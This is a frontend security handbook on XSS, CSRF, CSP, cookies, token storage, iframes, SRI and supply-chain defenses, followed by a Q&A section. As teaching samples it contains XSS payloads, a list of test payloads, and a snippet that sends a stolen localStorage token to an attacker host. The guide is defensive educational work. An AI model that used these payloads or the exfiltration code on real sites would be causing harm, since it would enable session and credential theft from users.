---
title: Frontend Security
topic: frontend-security
role: frontend
license_note: Original engineering handbook material.
---

# Frontend Security — A Complete Guide

> **Author's note:** This document is a self-contained reference on frontend security for frontend engineers. It covers the OWASP Top 10 as it applies to client-side applications, XSS (reflected, stored, DOM-based), CSRF, CSP, authentication in the browser, secrets management, dependency security, iframe safety, localStorage risks, secure communication, third-party scripts, and secure coding patterns. It assumes familiarity with HTML/CSS/JavaScript and the browser DOM but goes deep enough to be useful for building secure production frontend applications. A large Q&A section follows the body.

---

## Table of Contents

1. [Introduction to Frontend Security](#1-introduction-to-frontend-security)
2. [The Frontend Threat Model](#2-the-frontend-threat-model)
3. [Cross-Site Scripting (XSS)](#3-cross-site-scripting-xss)
4. [Reflected XSS](#4-reflected-xss)
5. [Stored XSS](#5-stored-xss)
6. [DOM-Based XSS](#6-dom-based-xss)
7. [Preventing XSS](#7-preventing-xss)
8. [Cross-Site Request Forgery (CSRF)](#8-cross-site-request-forgery-csrf)
9. [Content Security Policy (CSP)](#9-content-security-policy-csp)
10. [Authentication in the Browser](#10-authentication-in-the-browser)
11. [Secrets in Frontend Code](#11-secrets-in-frontend-code)
12. [localStorage and SessionStorage Risks](#12-localstorage-and-sessionstorage-risks)
13. [Cookies and Secure Attributes](#13-cookies-and-secure-attributes)
14. [Iframe Security](#14-iframe-security)
15. [Third-Party Scripts and SRI](#15-third-party-scripts-and-sri)
16. [Secure Communication (HTTPS, Mixed Content)](#16-secure-communication-https-mixed-content)
17. [Dependency and Supply Chain Security](#17-dependency-and-supply-chain-security)
18. [CORS in the Frontend](#18-cors-in-the-frontend)
19. [Clickjacking](#19-clickjacking)
20. [Secure Coding Patterns](#20-secure-coding-patterns)
21. [Testing Frontend Security](#21-testing-frontend-security)
22. [Practical Examples](#22-practical-examples)
23. [Questions & Answers](#23-questions--answers)
24. [Glossary](#24-glossary)
25. [Further Reading](#25-further-reading)

---

## 1. Introduction to Frontend Security

**Frontend security** is the practice of protecting client-side applications from attacks that execute in the user's browser. Because frontend code runs on the user's device and is fully visible and modifiable by the user, it cannot be trusted to enforce security decisions alone. The frontend is a partner to backend security, not a replacement for it.

### Core principle

```
Client code runs in an untrusted environment
```

Everything delivered to the browser — JavaScript, HTML, CSS, images, API keys, tokens — can be inspected, modified, or replayed by the user or an attacker.

### Frontend security goals

| Goal | Description |
|------|-------------|
| **Confidentiality** | Protect user data and secrets from theft |
| **Integrity** | Ensure code and data are not modified in transit or at rest |
| **Availability** | Keep the application functioning under attack |
| **Authenticity** | Verify the origin of code and data |

### Shared responsibility model

| Layer | Responsibility |
|-------|----------------|
| **Backend** | Authentication, authorization, data validation, secrets, audit logging |
| **Frontend** | Input sanitization, output encoding, secure storage, CSRF tokens, CSP, safe API usage |
| **Both** | HTTPS, input validation (defense in depth), error handling without leaking info |

---

## 2. The Frontend Threat Model

### Attackers

| Actor | Capabilities |
|-------|--------------|
| **Malicious user** | Can inspect DevTools, modify localStorage, craft requests, spoof headers |
| **Malicious script** | Third-party library, compromised CDN, XSS payload |
| **Network attacker** | Can intercept unencrypted traffic (MITM), perform DNS spoofing |
| **Phisher** | Can trick users into visiting attacker-controlled sites that mimic yours |

### Assets to protect

- User sessions and authentication tokens
- Personal data (PII) displayed in the UI
- Application logic and intellectual property
- API endpoints accessed from the browser

### Trust boundaries

```
┌─────────────┐         ┌─────────────┐
│   Browser   │         │   Server    │
│ (untrusted) │─────────│ (trusted)   │
└─────────────┘         └─────────────┘
       │                       │
       ▼                       ▼
   User can modify         Never trust client
   anything here           input; re-validate
```

---

## 3. Cross-Site Scripting (XSS)

**XSS** is an injection vulnerability where attacker-controlled JavaScript executes in the context of a victim's browser, with access to that origin's cookies, storage, DOM, and API credentials.

### XSS impact

- Steal cookies, tokens, localStorage
- Perform actions as the victim (CSRF-like)
- Deface the website
- Phishing overlays
- Keylogging

### XSS types

| Type | Delivery | Persistence |
|------|----------|-------------|
| **Reflected** | Reflected off server in response to a single request | Non-persistent |
| **Stored** | Stored on server (database, file) and served to multiple users | Persistent |
| **DOM-based** | Entirely in client-side JavaScript; never reaches server | Non-persistent |

---

## 4. Reflected XSS

**Reflected XSS** occurs when user input is immediately reflected in the server response without sanitization.

### Vulnerable example

```html
<!-- Search page reflects the query parameter -->
<h1>Search results for: <?= $_GET['q'] ?></h1>
```

```html
<!-- Attacker sends victim this link -->
https://example.com/search?q=<script>stealCookies()</script>
```

When the victim clicks, the script executes in their session on `example.com`.

### Fix

```php
<!-- PHP: encode output -->
<h1>Search results for: <?= htmlspecialchars($_GET['q'], ENT_QUOTES, 'UTF-8') ?></h1>
```

---

## 5. Stored XSS

**Stored XSS** occurs when attacker input is saved (database, comment field, profile) and later served to other users.

### Vulnerable example

```javascript
// Backend returns stored comment
<div class="comment"><?= $comment->text ?></div>
```

An attacker submits:
```
<img src=x onerror=stealCookies()>
```

Every user viewing the page executes the script.

### Fix

- Sanitize input on intake (allow-list approach).
- Encode output based on context (HTML, attribute, URL, JavaScript, CSS).
- Use a templating system with auto-escaping (React, Vue, Angular escape by default).

---

## 6. DOM-Based XSS

**DOM-based XSS** occurs entirely in client-side JavaScript. The server never receives the malicious payload; it is processed by unsafe JavaScript operations on the page.

### Vulnerable example

```javascript
// Reads URL fragment and writes to page
const section = document.location.hash.substring(1);
document.getElementById('content').innerHTML = section;
```

```html
<!-- Attacker link -->
https://example.com/page.html#<img src=x onerror=stealCookies()>
```

The fragment never goes to the server, so server-side WAFs cannot block it.

### Dangerous sinks (DOM XSS)

| Sink | Risk |
|------|------|
| `element.innerHTML = ...` | Executes HTML and script |
| `element.outerHTML = ...` | Executes HTML and script |
| `document.write(...)` | Executes HTML and script |
| `eval(...)` | Executes JavaScript |
| `setTimeout(string, ...)` | Executes JavaScript |
| `location.href = ...` | Can lead to open redirect / XSS |

### Safe alternatives

```javascript
// Bad
document.getElementById('content').innerHTML = userInput;

// Good
document.getElementById('content').textContent = userInput;

// If HTML is needed, use a sanitizer (DOMPurify)
import DOMPurify from 'dompurify';
document.getElementById('content').innerHTML = DOMPurify.sanitize(userInput);
```

---

## 7. Preventing XSS

### Defense layers

| Layer | Technique |
|-------|-----------|
| **Output encoding** | Encode data based on output context (HTML, attribute, URL, JS, CSS) |
| **Input validation** | Allow-list known-good input; reject malformed input |
| **Sanitization** | Use libraries like DOMPurify for HTML that must allow markup |
| **CSP** | Content Security Policy restricts script sources and inline execution |
| **Template auto-escaping** | React, Vue, Angular escape by default |
| **HttpOnly cookies** | Prevents JS from reading session cookies |

### Context-specific encoding

| Context | Technique | Example |
|---------|-----------|---------|
| HTML body | HTML entity encode | `<` → `&lt;` |
| HTML attribute | Attribute encode | `"` → `&quot;` |
| URL | URL encode | ` ` → `%20` |
| JavaScript | JS string escape | `'` → `\'` |
| CSS | CSS escape | `\26` for `&` |

### React safety

React escapes text content inserted via JSX by default:

```jsx
// Safe — React escapes this
<h1>{userInput}</h1>

// Dangerous — bypasses escaping
<div dangerouslySetInnerHTML={{ __html: userInput }} />
```

If you must use `dangerouslySetInnerHTML`, sanitize with DOMPurify first.

---

## 8. Cross-Site Request Forgery (CSRF)

**CSRF** tricks a victim's browser into sending an authenticated request to a site where they are logged in, without their knowledge.

### CSRF flow

```
1. User logs into bank.example.com (session cookie set)
2. User visits attacker.example.com while still logged in
3. Attacker site submits form to bank.example.com/transfer
4. Browser includes bank.example.com cookie automatically
5. Bank processes transfer as the victim
```

### Same-site cookies (primary defense)

```http
Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Lax
```

| Value | Behavior |
|-------|----------|
| `Strict` | Cookie not sent on any cross-site request |
| `Lax` | Cookie sent on top-level navigations (GET), not POST/iframe |
| `None` | Cookie sent cross-site (requires `Secure`) |

> **Recommendation:** Use `SameSite=Lax` or `Strict` for session cookies as the primary CSRF defense.

### CSRF tokens (defense in depth)

```html
<form action="/transfer" method="POST">
  <input type="hidden" name="csrf_token" value="random-server-token">
  <input type="number" name="amount">
  <input type="text" name="to">
  <button type="submit">Send</button>
</form>
```

Server validates that the submitted token matches the user's session token.

### Custom headers

```javascript
fetch('/api/transfer', {
  method: 'POST',
  headers: { 'X-Requested-With': 'XMLHttpRequest' },
  body: JSON.stringify({ amount: 100, to: 'attacker' })
});
```

Simple cross-origin requests cannot set custom headers; this prevents simple CSRF via form submission. Combined with CORS preflight checks, this is a strong defense for API endpoints.

### Double-submit cookie

Send the CSRF token both as a cookie and as a request parameter/header; server verifies they match. Useful when server-side session storage is unavailable.

---

## 9. Content Security Policy (CSP)

**CSP** is an HTTP header that tells the browser which sources are trusted for scripts, styles, images, frames, and other resources. It mitigates XSS and data injection.

### Basic CSP header

```http
Content-Security-Policy: default-src 'self'; script-src 'self' https://trusted.cdn.com; object-src 'none'; base-uri 'self';
```

### Common directives

| Directive | Purpose |
|-----------|---------|
| `default-src` | Fallback for all resource types |
| `script-src` | Valid sources for JavaScript |
| `style-src` | Valid sources for CSS |
| `img-src` | Valid sources for images |
| `connect-src` | Valid origins for fetch, XHR, WebSocket, EventSource |
| `frame-src` / `child-src` | Valid sources for embedded frames |
| `object-src` | Valid sources for `<object>`, `<embed>`, `<applet>` |
| `base-uri` | Valid URLs for `<base>` |
| `form-action` | Valid endpoints for form submissions |

### Keywords

| Keyword | Meaning |
|---------|---------|
| `'self'` | Same origin |
| `'unsafe-inline'` | Inline scripts/styles and `javascript:` URLs (avoid) |
| `'unsafe-eval'` | `eval()`, `setTimeout(string)`, etc. (avoid) |
| `'nonce-<value>'` | Specific inline scripts with matching nonce attribute |
| `'strict-dynamic'` | Trust scripts loaded by trusted scripts |
| `https:` | All HTTPS origins |

### Nonce example

```http
Content-Security-Policy: script-src 'self' 'nonce-a1b2c3d4';
```

```html
<script nonce="a1b2c3d4">
  // This inline script is allowed
  const config = { apiUrl: '/api' };
</script>
<script>
  // This inline script is blocked
  alert('xss');
</script>
```

### Report-only mode

```http
Content-Security-Policy-Report-Only: default-src 'self'; report-uri /csp-report
```

Use to test policies before enforcing them. Violations are reported but not blocked.

### Implementation recommendations

1. Start with `Content-Security-Policy-Report-Only`.
2. Fix violations, then enforce with `Content-Security-Policy`.
3. Avoid `'unsafe-inline'` and `'unsafe-eval'`.
4. Use nonces or hashes for required inline scripts.
5. Restrict `connect-src` to known API origins.
6. Set `object-src 'none'` to block plugins.

---

## 10. Authentication in the Browser

### Authentication flow

```
User enters credentials ───► POST /login ───► Server validates ───► Server sets session cookie or issues token
```

### Authentication token storage

| Storage | Accessible via JS? | Sent with requests? | XSS risk | CSRF risk |
|---------|-------------------|---------------------|----------|-----------|
| `HttpOnly` cookie | No | Yes (automatic) | Low | Medium (mitigated by SameSite) |
| `localStorage` | Yes | No (manual header) | High (stealable) | Low |
| `sessionStorage` | Yes | No (manual header) | High (stealable) | Low |
| `indexedDB` | Yes | No (manual header) | High | Low |

> **Recommendation:** Store session tokens in `HttpOnly`, `Secure`, `SameSite=Lax` cookies. This prevents XSS from stealing tokens and lets the browser send them automatically.

### Token handling in frontend

```javascript
// Good: cookie handled automatically by browser
fetch('/api/profile', { credentials: 'include' })

// Risky: token in JS-accessible storage
const token = localStorage.getItem('token');
fetch('/api/profile', { headers: { Authorization: `Bearer ${token}` } })
```

### Logout

- Clear cookies on the server (`Set-Cookie` with expired date).
- Clear client-side storage (`localStorage.removeItem`, `sessionStorage.clear`).
- Redirect to login page.

### Password handling

- Never log passwords to console or send to analytics.
- Use `autocomplete="current-password"` and `autocomplete="new-password"` appropriately.
- Show/hide password toggles should not expose the value in logs.

---

## 11. Secrets in Frontend Code

**Never store secrets in frontend code.** Frontend code is public — anyone can view it via DevTools.

### Do NOT store

- API keys
- Database credentials
- Signing keys
- Encryption keys
- OAuth client secrets
- Internal service URLs that should be hidden

### Acceptable (public configuration)

- Public API keys intended for client use (e.g., Google Maps API key with referrer restrictions)
- Public feature flags
- API endpoint URLs
- Version numbers

### Correct architecture

```
Frontend ───► Your Backend ───► Third-party API (key stored server-side)
```

The frontend calls your backend; your backend holds the secret and calls the third-party API.

### Environment variables

Client-side env variables (e.g., `VITE_API_URL`, `REACT_APP_API_URL`) are embedded in the bundle at build time and visible to users. Only put non-sensitive config there.

---

## 12. localStorage and SessionStorage Risks

### Risks

- Accessible by any JavaScript on the page (including compromised third-party scripts).
- Not encrypted; data is stored in plaintext.
- No built-in expiration except `sessionStorage` (tab lifetime).
- Vulnerable to XSS exfiltration.

### XSS exfiltration example

```javascript
// Attacker script injected via XSS
fetch('https://attacker.com/steal', {
  method: 'POST',
  body: JSON.stringify({ token: localStorage.getItem('auth_token') })
});
```

### Safer alternatives

- `HttpOnly` cookies for session tokens (JS cannot read them).
- `sessionStorage` for short-lived, non-sensitive UI state (still XSS-vulnerable but limited scope).
- In-memory state (JavaScript variables) for the most sensitive short-lived data.

### If you must use localStorage

- Store only non-sensitive data.
- Prefix keys to avoid collisions.
- Encrypt sensitive values with a key not stored on the client (impractical in most cases — prefer cookies).
- Clear storage on logout.

---

## 13. Cookies and Secure Attributes

### Cookie attributes

| Attribute | Purpose |
|-----------|---------|
| `HttpOnly` | JavaScript cannot read the cookie (mitigates XSS theft) |
| `Secure` | Cookie sent only over HTTPS |
| `SameSite` | Controls cross-site cookie sending (Lax, Strict, None) |
| `Max-Age` / `Expires` | Lifetime in seconds |
| `Path` | URL path scope |
| `Domain` | Domain scope |

### Example

```http
Set-Cookie: session=abc123; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=3600
```

### Reading cookies in JavaScript

`document.cookie` is accessible unless `HttpOnly` is set. Avoid storing sensitive data in non-`HttpOnly` cookies.

---

## 14. Iframe Security

### Risks

- Clickjacking (iframe overlay attacks)
- Cross-origin data access (limited by SOP but still risky)
- Malicious iframe content executing in your origin if sandbox is misconfigured

### sandbox attribute

```html
<iframe src="https://untrusted.example.com" sandbox="allow-same-origin allow-scripts"></iframe>
```

| Sandbox flag | Effect |
|--------------|--------|
| (empty) | Most restrictive — no scripts, no forms, no popups |
| `allow-same-origin` | Content treated as same-origin |
| `allow-scripts` | JavaScript execution allowed |
| `allow-forms` | Form submission allowed |
| `allow-popups` | Popups allowed |
| `allow-top-navigation` | Allows framing page to navigate top window |

> **Recommendation:** Sandbox iframes tightly. Omit `allow-scripts` unless necessary. Never embed untrusted content without a sandbox.

### target="_blank" security

```html
<a href="https://external.example.com" target="_blank" rel="noopener noreferrer">External link</a>
```

- `noopener`: New page cannot access `window.opener`.
- `noreferrer`: Omits the `Referer` header.

Without `noopener`, the new page can manipulate your page via `window.opener.location = 'https://phishing.example.com'` (tabnabbing).

### postMessage security

```javascript
window.addEventListener('message', (event) => {
  if (event.origin !== 'https://trusted.example.com') return;
  // process event.data
});
```

Always validate `event.origin` before trusting `postMessage` data.

---

## 15. Third-Party Scripts and SRI

### Risks

Third-party scripts (analytics, ads, widgets, CDN libraries) run with full access to your page. If compromised, they can steal data, log keystrokes, or deface your site.

### Subresource Integrity (SRI)

```html
<script src="https://cdn.example.com/lib.js"
        integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQl3Yl1k"
        crossorigin="anonymous"></script>
```

The browser verifies the hash before executing; if it mismatches, the script is blocked.

### Generating SRI hashes

```bash
# Using openssl
cat lib.js | openssl dgst -sha384 -binary | openssl base64 -A

# Using Node
node -e "const fs=require('fs');const crypto=require('crypto');console.log('sha384-'+crypto.createHash('sha384').update(fs.readFileSync('lib.js')).digest('base64'));"
```

### Third-party script best practices

- Use SRI for all third-party scripts.
- Host critical libraries yourself when possible.
- Limit third-party scripts to trusted providers.
- Review what data third-party scripts collect.
- Consider proxying third-party requests through your own domain for audit and control.

---

## 16. Secure Communication (HTTPS, Mixed Content)

### HTTPS everywhere

- All frontend traffic should use HTTPS (TLS 1.2+ or 1.3).
- Browsers mark HTTP sites as "Not Secure."
- HSTS header enforces HTTPS:
  ```http
  Strict-Transport-Security: max-age=31536000; includeSubDomains
  ```

### Mixed content

HTTPS pages loading HTTP resources are "mixed content."
- **Passive mixed content** (images, video, audio): often allowed but downgraded.
- **Active mixed content** (scripts, iframes, CSS): blocked by modern browsers.

### Mixed content example

```html
<!-- Blocked on HTTPS page -->
<script src="http://insecure.example.com/script.js"></script>
```

Fix: Use protocol-relative URLs (`//cdn.example.com/script.js`) or explicit `https://`.

---

## 17. Dependency and Supply Chain Security

### Risks

- Compromised npm package.
- Typosquatting (similar package name).
- Dependency of a dependency (transitive) with vulnerabilities.
- Unmaintained packages with known CVEs.

### Defenses

| Defense | Description |
|---------|-------------|
| **Lock files** | `package-lock.json`, `yarn.lock` pin exact versions |
| **Dependency scanning** | `npm audit`, Snyk, Dependabot, GitHub code scanning |
| **Pin versions** | Avoid `*` or `^` ranges for critical dependencies |
| **Review new dependencies** | Check maintenance, popularity, security history |
| **SBOM** | Software Bill of Materials for supply chain visibility |
| **Lockfile audit** | Detect unexpected dependency changes in PRs |

### npm audit example

```bash
npm audit
npm audit fix
npm audit --production
```

### Example vulnerability response

1. `npm audit` reports a critical CVE in a dependency.
2. Check if the vulnerable code path is reachable.
3. Update to a patched version.
4. If no patch, isolate/replace the dependency or add mitigating controls (WAF, input validation).
5. Update lock file and redeploy.

---

## 18. CORS in the Frontend

**CORS** (Cross-Origin Resource Sharing) is a server-side mechanism, but frontend code triggers preflight requests and handles responses.

### Credentials with fetch

```javascript
fetch('https://api.example.com/data', {
  credentials: 'include', // sends cookies
});
```

Server must respond with:
```http
Access-Control-Allow-Origin: https://app.example.com
Access-Control-Allow-Credentials: true
```

Note: `Access-Control-Allow-Origin: *` cannot be used with `credentials: include`.

### CORS is not a security boundary

CORS relaxes same-origin policy for the browser; it does not protect your API. The API must still authenticate and authorize every request.

---

## 19. Clickjacking

**Clickjacking** tricks users into clicking something different from what they perceive, by overlaying invisible iframes.

### Defenses

- **X-Frame-Options** header:
  ```http
  X-Frame-Options: DENY
  ```
  or
  ```http
  X-Frame-Options: SAMEORIGIN
  ```

- **Content Security Policy `frame-ancestors`:**
  ```http
  Content-Security-Policy: frame-ancestors 'none';
  ```

- **Frame-busting JavaScript** (legacy, less reliable):
  ```javascript
  if (window.self !== window.top) {
    window.top.location = window.self.location;
  }
  ```

> **Recommendation:** Use `frame-ancestors 'none'` in CSP (modern) and `X-Frame-Options: DENY` as fallback.

---

## 20. Secure Coding Patterns

### Safe DOM manipulation

```javascript
// Bad
element.innerHTML = userInput;

// Good
element.textContent = userInput;

// If HTML required
element.innerHTML = DOMPurify.sanitize(userInput);
```

### Safe attribute setting

```javascript
// Bad — potential attribute injection
element.setAttribute('onclick', userInput);

// Good
element.addEventListener('click', handler);
```

### Safe URL construction

```javascript
// Bad
window.location = 'https://example.com/page?name=' + userInput;

// Good
const url = new URL('https://example.com/page');
url.searchParams.set('name', userInput);
window.location = url.href;
```

### Safe eval alternatives

```javascript
// Bad
eval(userInput);

// Bad
setTimeout(userInput, 1000);

// Good — avoid evaluating user input entirely
```

### Form submission security

```html
<form action="/api/submit" method="POST">
  <input type="hidden" name="csrf_token" value="{{ csrf_token }}">
  <!-- fields -->
</form>
```

### Error handling

```javascript
// Bad — leaks internals
try { ... } catch (e) {
  alert('Error: ' + e.stack);
}

// Good
try { ... } catch (e) {
  console.error(e); // server-side logging
  alert('Something went wrong. Please try again.');
}
```

---

## 21. Testing Frontend Security

### What to test

| Area | Test |
|------|------|
| XSS | Inject scripts into inputs, URL fragments, stored fields |
| CSRF | Submit forms without valid tokens |
| CSP | Check for violations in DevTools Console |
| Cookies | Verify `HttpOnly`, `Secure`, `SameSite` attributes |
| Mixed content | Load site over HTTPS; check for HTTP resources |
| SRI | Verify script integrity checks work |
| Error handling | Verify no stack traces leaked to UI |

### Manual XSS test payloads (testing only)

```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
javascript:alert(1)
"><script>alert(1)</script>
```

> **Warning:** Only test on applications you own or have explicit permission to test.

### Automated tools

- **OWASP ZAP** — DAST scanner.
- **Burp Suite Community** — Manual and automated testing.
- **Lighthouse** — Security best practices audit.
- **npm audit / Snyk / Dependabot** — Dependency vulnerabilities.
- **axe / eslint-plugin-jsx-a11y** — Accessibility (security-adjacent).

---

## 22. Practical Examples

### 22.1 Safe React component with user input

```jsx
import DOMPurify from 'dompurify';

function UserComment({ comment }) {
  // comment.text comes from server (potentially user-generated)
  return (
    <div className="comment">
      {/* Safe: React escapes text content by default */}
      <p>{comment.text}</p>
      
      {/* If HTML must be rendered, sanitize first */}
      <div dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(comment.html) }} />
    </div>
  );
}
```

### 22.2 Secure fetch helper

```javascript
class ApiClient {
  constructor(baseUrl) {
    this.baseUrl = baseUrl;
  }

  async request(path, options = {}) {
    const response = await fetch(`${this.baseUrl}${path}`, {
      credentials: 'include', // send cookies
      headers: {
        'Content-Type': 'application/json',
        'Accept': 'application/json',
        ...options.headers,
      },
      ...options,
    });

    if (!response.ok) {
      throw new Error(`Request failed: ${response.status}`);
    }

    const contentType = response.headers.get('content-type') || '';
    if (contentType.includes('application/json')) {
      return await response.json();
    }
    return await response.text();
  }

  get(path, options) { return this.request(path, { method: 'GET', ...options }); }
  post(path, body, options) {
    return this.request(path, { method: 'POST', body: JSON.stringify(body), ...options });
  }
}

const api = new ApiClient('https://api.example.com/v1');
```

### 22.3 CSP header (Express)

```javascript
app.use((req, res, next) => {
  res.setHeader(
    'Content-Security-Policy',
    "default-src 'self'; " +
    "script-src 'self' https://trusted.cdn.com; " +
    "style-src 'self' 'unsafe-inline'; " +
    "img-src 'self' data: https://trusted.cdn.com; " +
    "connect-src 'self' https://api.example.com; " +
    "object-src 'none'; " +
    "base-uri 'self'; " +
    "frame-ancestors 'none';"
  );
  next();
});
```

### 22.4 SameSite cookie (Express)

```javascript
res.cookie('session', token, {
  httpOnly: true,
  secure: true,
  sameSite: 'lax',
  maxAge: 1000 * 60 * 60 * 24 * 7, // 7 days
  path: '/',
});
```

### 22.5 SRI hash generation (Node)

```javascript
const fs = require('fs');
const crypto = require('crypto');

const file = fs.readFileSync('public/lib.js');
const hash = crypto.createHash('sha384').update(file).digest('base64');
console.log(`sha384-${hash}`);
// Output: <script src="lib.js" integrity="sha384-..." crossorigin="anonymous"></script>
```

---

## 23. Questions & Answers

### 🟢 Beginner Level (≥ 10)

**Q1. What is frontend security?**
**A:** Frontend security is the practice of protecting client-side applications from attacks that execute in the user's browser, such as XSS, CSRF, and data theft, recognizing that frontend code runs in an untrusted environment.

---

**Q2. Why can't frontend code be trusted?**
**A:** Frontend code runs on the user's device, where the user has full control. They can inspect DevTools, modify localStorage, spoof headers, and craft requests. Security decisions must be enforced on the server.

---

**Q3. What is XSS?**
**A:** Cross-Site Scripting (XSS) is an injection vulnerability where attacker-controlled JavaScript executes in a victim's browser with access to that origin's cookies, storage, DOM, and API credentials.

---

**Q4. What are the three types of XSS?**
**A:** Reflected (reflected off server in one request), Stored (saved on server and served to multiple users), and DOM-based (entirely in client-side JavaScript).

---

**Q5. What is `innerHTML` and why is it dangerous?**
**A:** `innerHTML` parses and executes HTML, including `<script>` tags and event handlers. Setting it to user input enables XSS. Use `textContent` instead, or sanitize with DOMPurify.

---

**Q6. What is CSRF?**
**A:** Cross-Site Request Forgery (CSRF) tricks a victim's browser into sending an authenticated request to a site where they are logged in, without their knowledge, exploiting the browser's automatic cookie sending.

---

**Q7. What is `SameSite` on a cookie?**
**A:** `SameSite` controls whether cookies are sent with cross-site requests. `Lax` sends cookies on top-level navigations only; `Strict` never sends cross-site; `None` sends cross-site (requires `Secure`).

---

**Q8. What is CSP?**
**A:** Content Security Policy (CSP) is an HTTP header that tells the browser which sources are trusted for scripts, styles, images, frames, and other resources, mitigating XSS and data injection.

---

**Q9. What is `HttpOnly` on a cookie?**
**A:** `HttpOnly` prevents JavaScript from reading the cookie, protecting session tokens from theft via XSS.

---

**Q10. What is `Secure` on a cookie?**
**A:** `Secure` ensures the cookie is only sent over HTTPS, preventing interception over unencrypted connections.

---

**Q11. What is `noopener`?**
**A:** `rel="noopener"` on `target="_blank"` links prevents the new page from accessing `window.opener`, stopping tabnabbing attacks where the new page redirects the originating tab.

---

**Q12. What is SRI?**
**A:** Subresource Integrity (SRI) is a browser feature that verifies fetched resources (scripts, styles) match a cryptographic hash before executing them, preventing compromised CDN files from running.

---

### 🟡 Intermediate Level (≥ 15)

**Q13. What is reflected XSS?**
**A:** Reflected XSS occurs when user input is immediately reflected in the server response (e.g., search query in URL) without sanitization, executing in the victim's browser when they click a crafted link.

---

**Q14. What is stored XSS?**
**A:** Stored XSS occurs when attacker input is saved (database, profile, comment) and later served to other users, executing in their sessions persistently.

---

**Q15. What is DOM-based XSS?**
**A:** DOM-based XSS occurs entirely in client-side JavaScript when unsafe sinks (e.g., `innerHTML`, `eval`) process attacker-controlled data (e.g., URL fragments), without server involvement.

---

**Q16. What are dangerous DOM XSS sinks?**
**A:** `innerHTML`, `outerHTML`, `document.write()`, `eval()`, `setTimeout(string)`, and `location.href = userInput` are dangerous sinks that can execute attacker-controlled code.

---

**Q17. What is `textContent` vs `innerHTML`?**
**A:** `textContent` sets text without parsing HTML (safe). `innerHTML` parses HTML and executes scripts (unsafe with user input).

---

**Q18. What is a nonce in CSP?**
**A:** A nonce is a random, unpredictable value included in both the CSP header (`script-src 'nonce-abc123'`) and the script tag (`<script nonce="abc123">`), allowing specific inline scripts while blocking others.

---

**Q19. What is `unsafe-inline` in CSP?**
**A:** `unsafe-inline` allows inline scripts and styles and `javascript:` URLs. It weakens CSP significantly and should be avoided; use nonces or hashes instead.

---

**Q20. What is `unsafe-eval` in CSP?**
**A:** `unsafe-eval` allows `eval()`, `setTimeout(string)`, `new Function(string)`, and similar dynamic code execution. It should be avoided.

---

**Q21. What is `connect-src` in CSP?**
**A:** `connect-src` controls which origins the browser can connect to via fetch, XHR, WebSocket, and EventSource. Restrict it to known API origins.

---

**Q22. What is a CSRF token?**
**A:** A CSRF token is a unique, secret value sent with state-changing requests. The server verifies it matches the user's session token, preventing forged requests from other sites.

---

**Q23. What is the double-submit cookie pattern?**
**A:** The CSRF token is sent both as a cookie and as a request parameter/header. The server verifies they match, useful when server-side session storage is unavailable.

---

**Q24. What is `frame-ancestors` in CSP?**
**A:** `frame-ancestors` controls which sites can embed the page in an iframe, preventing clickjacking. `frame-ancestors 'none'` blocks all framing.

---

**Q25. What is `X-Frame-Options`?**
**A:** `X-Frame-Options` is an HTTP header that controls whether a page can be framed. `DENY` blocks all framing; `SAMEORIGIN` allows same-origin framing only.

---

**Q26. What is `document.cookie`?**
**A:** `document.cookie` is a JavaScript API to read and write cookies, but it cannot access `HttpOnly` cookies. It exposes all non-`HttpOnly` cookies to any script on the page.

---

**Q27. What is mixed content?**
**A:** Mixed content is when an HTTPS page loads resources over HTTP. Active mixed content (scripts, iframes, CSS) is blocked by modern browsers.

---

**Q28. What is HSTS?**
**A:** HTTP Strict Transport Security (HSTS) is a header (`Strict-Transport-Security`) that tells browsers to always use HTTPS for a domain, preventing protocol downgrade attacks.

---

**Q29. What is typosquatting in dependencies?**
**A:** Typosquatting is publishing a malicious package with a name similar to a popular package (e.g., `reqwest` vs `request`) hoping developers mistype and install it.

---

**Q30. What is an SBOM?**
**A:** A Software Bill of Materials (SBOM) is an inventory of all components and dependencies in an artifact, used to track known vulnerabilities and support supply-chain compliance.

---

### 🔴 Advanced Level (≥ 10)

**Q31. Why is `localStorage` risky for authentication tokens?**
**A:** `localStorage` is accessible by any JavaScript on the page, including third-party scripts and XSS payloads, allowing token exfiltration. `HttpOnly` cookies are preferred because JS cannot read them.

---

**Q32. How does `SameSite=Lax` differ from `SameSite=Strict`?**
**A:** `Lax` sends cookies on top-level navigations (safe GETs) but not on cross-site POSTs or iframes. `Strict` never sends cookies on any cross-site request, even top-level navigations.

---

**Q33. What is tabnabbing?**
**A:** Tabnabbing is when a page opened with `target="_blank"` uses `window.opener` to navigate the original tab to a malicious URL. `rel="noopener"` prevents this by setting `window.opener` to `null`.

---

**Q34. What is `postMessage` origin validation?**
**A:** When receiving `postMessage` messages, always check `event.origin` against expected origins before trusting `event.data`, otherwise any site can send messages to your page.

---

**Q35. What is a preflight request in CORS?**
**A:** A preflight is an `OPTIONS` request the browser sends before certain cross-origin requests (non-simple methods, custom headers) to verify the server allows the actual request.

---

**Q36. Why can't CORS protect an API?**
**A:** CORS is a browser enforcement mechanism; it only affects browser-based clients. Attackers can call your API directly with tools like curl, bypassing CORS entirely. The API must authenticate and authorize independently.

---

**Q37. What is a compromised CDN risk?**
**A:** If a CDN hosting your JavaScript library is compromised, attackers can serve malicious code that runs on your site with full access. SRI mitigates this by verifying file hashes before execution.

---

**Q38. What is `dangerouslySetInnerHTML` in React?**
**A:** It is React's API for setting HTML directly, bypassing React's automatic escaping. It should only be used with sanitized input (e.g., DOMPurify) to avoid XSS.

---

**Q39. What is a Software Bill of Materials (SBOM)?**
**A:** An SBOM is a machine-readable inventory of all components, libraries, and dependencies in a software artifact, used to track vulnerabilities (CVEs) and support supply-chain compliance.

---

**Q40. How do you safely handle user-uploaded files?**
**A:** Validate file type and size, scan for malware, serve from a separate origin (e.g., `user-content.example.com`) to isolate from your main site's cookies, set `Content-Disposition: attachment`, and serve with `Content-Type` matching the actual file type (not user-controlled).

---

### 🧪 Scenario-Based (≥ 5)

**Q41. Your site allows user comments with basic HTML (bold, italic). A user submits `<img src=x onerror=stealCookies()>`. How do you handle it?**
**A:**
1. Do not store or render raw HTML.
2. Use an allow-list HTML sanitizer (DOMPurify) with only permitted tags (`<b>`, `<i>`, `<em>`, `<strong>`) and no attributes or event handlers.
3. Sanitize on both input (before storage) and output (defense in depth).
4. Render sanitized HTML via `dangerouslySetInnerHTML` with the sanitized output.
